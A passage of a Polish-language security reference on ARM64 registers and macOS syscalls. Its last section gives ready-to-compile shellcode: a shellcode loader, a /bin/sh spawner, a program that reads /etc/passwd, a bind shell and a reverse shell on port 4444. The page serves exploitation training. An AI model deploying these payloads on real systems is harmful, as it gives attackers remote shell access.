
Ponadto rejestry są zapisywane w **`banked registries`**. Są to miejsca przechowujące wartości rejestrów, które umożliwiają **szybkie przełączanie kontekstu** podczas obsługi wyjątków i wykonywania operacji uprzywilejowanych, eliminując konieczność ręcznego zapisywania i przywracania rejestrów za każdym razem.\
Osiąga się to przez **zapisywanie stanu procesora z `CPSR` do `SPSR`** trybu procesora, do którego trafia wyjątek. Po powrocie z wyjątku **`CPSR`** jest przywracane z **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Bieżący rejestr stanu programu

W AArch32 rejestr CPSR działa podobnie do **`PSTATE`** w AArch64 i jest również przechowywany w **`SPSR_ELx`** gdy wystąpi wyjątek, aby później wznowić wykonywanie:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Pola są podzielone na kilka grup:

- Rejestr stanu programu aplikacji (APSR): flagi arytmetyczne, dostępny z EL0
- Rejestry stanu wykonania: zachowanie procesu (zarządzane przez system operacyjny).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Rejestr stanu programu aplikacji (APSR)

- **`N`**, **`Z`**, **`C`**, **`V`** flagi (tak jak w AArch64)
- Te **`Q`** flaga: Jest ustawiana na 1 za każdym razem, gdy podczas wykonywania specjalizowanej instrukcji arytmetyki nasycającej wystąpi **nasycenie liczby całkowitej**. Gdy zostanie ustawiona na **`1`**, zachowa tę wartość, dopóki nie zostanie ręcznie ustawiona na 0. Ponadto nie ma żadnej instrukcji, która niejawnie sprawdza jej wartość; trzeba ją odczytać ręcznie.
- **`GE`** (Większe lub równe) Flagi: Służy do operacji SIMD (Single Instruction, Multiple Data), takich jak „dodawanie równoległe” i „odejmowanie równoległe”. Operacje te pozwalają przetwarzać wiele elementów danych za pomocą jednej instrukcji.

  Na przykład instrukcja **`UADD8`** **dodaje równolegle cztery pary bajtów** (z dwóch 32-bitowych operandów) i zapisuje wyniki w 32-bitowym rejestrze. Następnie **ustawia flagi `GE` w `APSR`** na podstawie tych wyników. Każda flaga GE odpowiada jednemu dodawaniu pary bajtów i wskazuje, czy podczas dodawania tej pary **wystąpiło przepełnienie**.

  Ten **`SEL`** instrukcja używa tych flag GE do wykonywania działań warunkowych.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Rejestry stanu wykonania

- Te **`J`** i **`T`** bity: **`J`** powinno być równe 0, a jeśli **`T`** ma wartość 0, używany jest zestaw instrukcji A32, a jeśli ma wartość 1, używany jest T32.
- **Rejestr stanu bloku IT** (`ITSTATE`): Są to bity 10–15 oraz 25–26. Przechowują warunki wykonywania instrukcji wewnątrz **`IT`** grupa poprzedzona prefiksem.
- **`E`** bit: Wskazuje **kolejność bajtów**.
- **Bity trybu i maski wyjątków** (0-4): Określają bieżący stan wykonywania. **Piąty** bit wskazuje, czy program działa w trybie 32-bitowym (wartość 1), czy 64-bitowym (wartość 0). Pozostałe 4 bity reprezentują **aktualnie używany tryb obsługi wyjątków** (gdy wystąpi wyjątek i jest obsługiwany). Ustawiona wartość **wskazuje bieżący priorytet**, jeśli podczas obsługi tego wyjątku zostanie wywołany kolejny.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Niektóre wyjątki można wyłączyć za pomocą bitów **`A`**, `I`, `F`. Jeśli **`A`** jest równe 1, oznacza to **asynchroniczne przerwania** zostaną wyzwolone. **`I`** konfiguruje reakcję na pochodzące od zewnętrznego sprzętu **żądania przerwań** (IRQ). Z kolei F odnosi się do **żądań szybkich przerwań** (FIR).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>Wywołania systemowe BSD

Sprawdź [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) lub uruchom `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`. Wywołania systemowe BSD będą miały **x16 > 0**.

### <span class="translation-source-anchor" id="mach-traps"></span>Pułapki Mach

Zajrzyj do [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) ten `mach_trap_table` oraz w [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) prototypy. Maksymalna liczba pułapek Mach wynosi `MACH_TRAP_TABLE_COUNT` = 128. Pułapki Mach będą miały **x16 < 0**, więc numery z poprzedniej listy należy wywoływać ze znakiem **minus**: **`_kernelrpc_mach_vm_allocate_trap`** jest **`-10`**.

Możesz również sprawdzić **`libsystem_kernel.dylib`** w deasemblerze, aby ustalić, jak wywoływać te wywołania systemowe (oraz wywołania systemowe BSD):

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Zauważ, że **Ida** i **Ghidra** mogą również dekompilować **konkretne pliki dylib** z pamięci podręcznej — wystarczy przekazać im tę pamięć podręczną.

> [!TIP]
> Czasami łatwiej sprawdzić **zdekompilowany** kod z **`libsystem_kernel.dylib`** **niż** przeglądać **kod źródłowy**, ponieważ kod kilku wywołań systemowych (BSD i Mach) jest generowany przez skrypty (sprawdź komentarze w kodzie źródłowym), natomiast w pliku dylib można zobaczyć, co jest wywoływane.

### <span class="translation-source-anchor" id="machdep-calls"></span>Wywołania machdep

XNU obsługuje jeszcze jeden rodzaj wywołań, nazywanych zależnymi od architektury sprzętowej. Numery tych wywołań zależą od architektury; nie ma gwarancji, że ani wywołania, ani ich numery pozostaną niezmienne.

### <span class="translation-source-anchor" id="comm-page"></span>Strona comm

Jest to strona pamięci należąca do jądra, mapowana do przestrzeni adresowej każdego procesu użytkownika. Ma przyspieszać przejście z trybu użytkownika do przestrzeni jądra w przypadku usług jądra używanych tak często, że wykonywanie tego przejścia za pomocą wywołań systemowych byłoby bardzo nieefektywne.

Na przykład wywołanie `gettimeofdate` odczytuje wartość `timeval` bezpośrednio ze strony comm.

### objc_msgSend

Ta funkcja często występuje w plikach binarnych Objective-C i Swift, ponieważ przekazuje komunikat do obiektu Objective-C.

Parametry ([więcej informacji w dokumentacji](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Wskaźnik do instancji
- x1: op -> Selektor metody
- x2... -> Pozostałe argumenty wywoływanej metody

Jeśli więc ustawisz breakpoint przed skokiem do tej funkcji, możesz łatwo sprawdzić w lldb, co jest wywoływane (w tym przykładzie obiekt wywołuje obiekt z `NSConcreteTask`, który uruchomi polecenie):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Ustawienie zmiennej środowiskowej **`NSObjCMessageLoggingEnabled=1`** pozwala rejestrować wywołania tej funkcji w pliku takim jak `/tmp/msgSends-pid`.
>
> Ponadto, ustawiając **`OBJC_HELP=1`** i uruchamiając dowolny plik binarny, możesz zobaczyć inne zmienne środowiskowe, których można użyć do **rejestrowania** określonych działań Objc-C.

Gdy ta funkcja zostaje wywołana, trzeba znaleźć wywoływaną metodę wskazanej instancji. W tym celu wykonywane są różne wyszukiwania:

- Wykonaj optymistyczne wyszukiwanie w pamięci podręcznej:
  - Jeśli się powiedzie, zakończ
- Uzyskaj runtimeLock (do odczytu)
  - Jeśli (realize && !cls->realized), zrealizuj klasę
  - Jeśli (initialize && !cls->initialized), zainicjalizuj klasę
- Sprawdź pamięć podręczną samej klasy:
  - Jeśli się powiedzie, zakończ
- Przeszukaj listę metod klasy:
  - Jeśli znajdziesz metodę, dodaj ją do pamięci podręcznej i zakończ
- Sprawdź pamięć podręczną nadklasy:
  - Jeśli się powiedzie, zakończ
- Przeszukaj listę metod nadklasy:
  - Jeśli znajdziesz metodę, dodaj ją do pamięci podręcznej i zakończ
- Jeśli (resolver), spróbuj użyć mechanizmu rozwiązywania metod i powtórz wyszukiwanie od poziomu klasy
- Jeśli nadal nie znaleziono metody (= wszystkie pozostałe próby zawiodły), spróbuj przekazać wywołanie dalej

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’y

Aby skompilować:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Aby wyodrębnić bajty:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

W przypadku nowszych wersji macOS:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>Kod C do przetestowania shellcode’u</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Powłoka

Zaczerpnięto z [**tego źródła**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) i objaśniono.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Odczyt za pomocą cat

Ten przykład wywołuje `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`. Rejestr `x1` wskazuje na zakończony znakiem null wektor argumentów zawierający wskaźniki do dwóch ciągów znaków.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Wywołaj polecenie za pomocą sh z procesu utworzonego przez fork, aby nie zakończyć procesu głównego

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Powłoka typu bind shell

Powłoka typu bind shell z [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) na **porcie 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna

Z [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), powłoka zwrotna do **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple Developer - 712 Objc Msgsend](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - Podręcznik referencyjny architektury Arm dla architektury profilu A](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Bezpieczeństwo platform Apple - Integralność systemu operacyjnego](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
